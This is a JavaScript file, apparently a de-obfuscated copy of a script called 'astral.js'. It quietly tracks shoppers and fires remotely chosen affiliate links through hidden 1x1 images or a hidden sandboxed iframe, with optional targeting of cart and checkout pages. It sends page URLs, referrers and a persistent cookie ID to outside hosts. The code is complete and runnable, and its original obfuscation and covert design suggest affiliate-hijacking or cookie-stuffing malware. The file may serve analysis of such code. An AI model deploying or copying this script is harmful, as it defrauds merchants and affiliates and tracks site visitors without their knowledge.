/**
 * astral.js — de-obfuscated / readable version
 * ------------------------------------------------------------------
 * This is a client-side tracking + affiliate-pixel loader.
 *
 * Flow:
 *   1. On page load it asks a remote "site-config" API whether tracking
 *      is enabled for the current hostname.
 *   2. If enabled (either always, or only on cart/checkout pages), it
 *      sends a user-tracking POST and then fires an affiliate pixel
 *      (or a fallback pixel) — as an <img> normally, or inside a
 *      sandboxed <iframe> when running on the host "katiadesigns.com".
 * ------------------------------------------------------------------
 */
(function () {
  'use strict';

  // --- Endpoints / constants (were obfuscated string-array lookups) ---
  const CONFIG_URL     = 'https://trackclcks.com/api/site-config?host=';
  const TRACK_URL      = 'https://adryoshop.com/api/track-user';
  const FALLBACK_PIXEL = 'https://adryoshop.com/api/fallback-pixel?id=';
  const SANDBOX_HOST   = 'katiadesigns.com';

  // Paths that count as "cart / checkout" pages.
  const CART_PATHS = ['cart', 'checkout', 'checkouts', 'pay', 'shipping', 'review-order', 'payment'];

  // --- Helpers ------------------------------------------------------

  // RFC4122-ish v4 UUID generator.
  function generateUUID() {
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (c) {
      const r = (Math.random() * 16) | 0;
      const v = c === 'x' ? r : (r & 0x3) | 0x8;
      return v.toString(16);
    });
  }

  // Read a cookie value by name.
  function getCookie(name) {
    const match = document.cookie.match(new RegExp('(?:^|; )' + name + '=([^;]*)'));
    return match ? decodeURIComponent(match[1]) : '';
  }

  // Load a URL inside a hidden, sandboxed iframe (used on SANDBOX_HOST).
  function injectIframe(url) {
    const frame = document.createElement('iframe');
    frame.src = url;
    frame.setAttribute('sandbox', 'allow-scripts allow-forms allow-same-origin allow-popups allow-popups-to-escape-sandbox');
    frame.style.display = 'none';
    frame.style.width   = '1px';
    frame.style.height  = '1px';
    frame.style.border  = '0';
    document.body.appendChild(frame);
  }

  // Fire a tracking/affiliate URL. Iframe on the sandbox host, else a 1x1 pixel image.
  function firePixel(url) {
    if (window.location.hostname === SANDBOX_HOST) {
      injectIframe(url);
      return;
    }
    const img = document.createElement('img');
    img.src = url;
    img.width = 1;
    img.height = 1;
    img.style.display = 'none';
    document.body.appendChild(img);
  }

  // True if the current path looks like a cart/checkout page.
  function isCartPage() {
    return CART_PATHS.some(function (path) {
      return window.location.pathname.toLowerCase().includes(path);
    });
  }

  // --- Core: send the user-tracking request, then fire a pixel ------
  async function sendTracking() {
    if (sessionStorage.getItem('tracking_done')) return;

    try {
      const uuid = getCookie('tracking_uuid') || generateUUID();

      // Persist the id for 30 days.
      const expires = new Date(Date.now() + 30 * 24 * 60 * 60 * 1000).toUTCString();
      document.cookie =
        'tracking_uuid=' + uuid + '; expires=' + expires + '; path=/; SameSite=Lax';

      const response = await fetch(TRACK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          url: location.href,
          referrer: document.referrer,
          unique_id: uuid,
          origin: location.hostname
        })
      });

      const data = await response.json();

      if (data.success && data.affiliate_url) {
        firePixel(data.affiliate_url);
        sessionStorage.setItem('tracking_done', '1');
      } else {
        firePixel(FALLBACK_PIXEL + uuid);
      }
    } catch (err) {
      console.error('Tracking error', err);
    }
  }

  // --- Entry: fetch remote config, decide whether to track ----------
  function init() {
    fetch(CONFIG_URL + encodeURIComponent(window.location.hostname))
      .then(function (res) {
        if (!res.ok) throw new Error('Config API Failed');
        return res.json();
      })
      .then(function (config) {
        if (!config || (!config.always && !config.cartExtra)) return;

        // "always" -> track on every page.
        if (config.always) sendTracking();

        // "cartExtra" -> track only on cart/checkout pages.
        if (config.cartExtra && isCartPage()) sendTracking();
      })
      .catch(function (err) {
        console.error('Config fetch failed:', err);
      });
  }

  // Run as soon as the DOM is ready.
  if (document.readyState === 'complete' || document.readyState === 'interactive') {
    init();
  } else {
    window.addEventListener('DOMContentLoaded', init, { once: true });
  }
})();
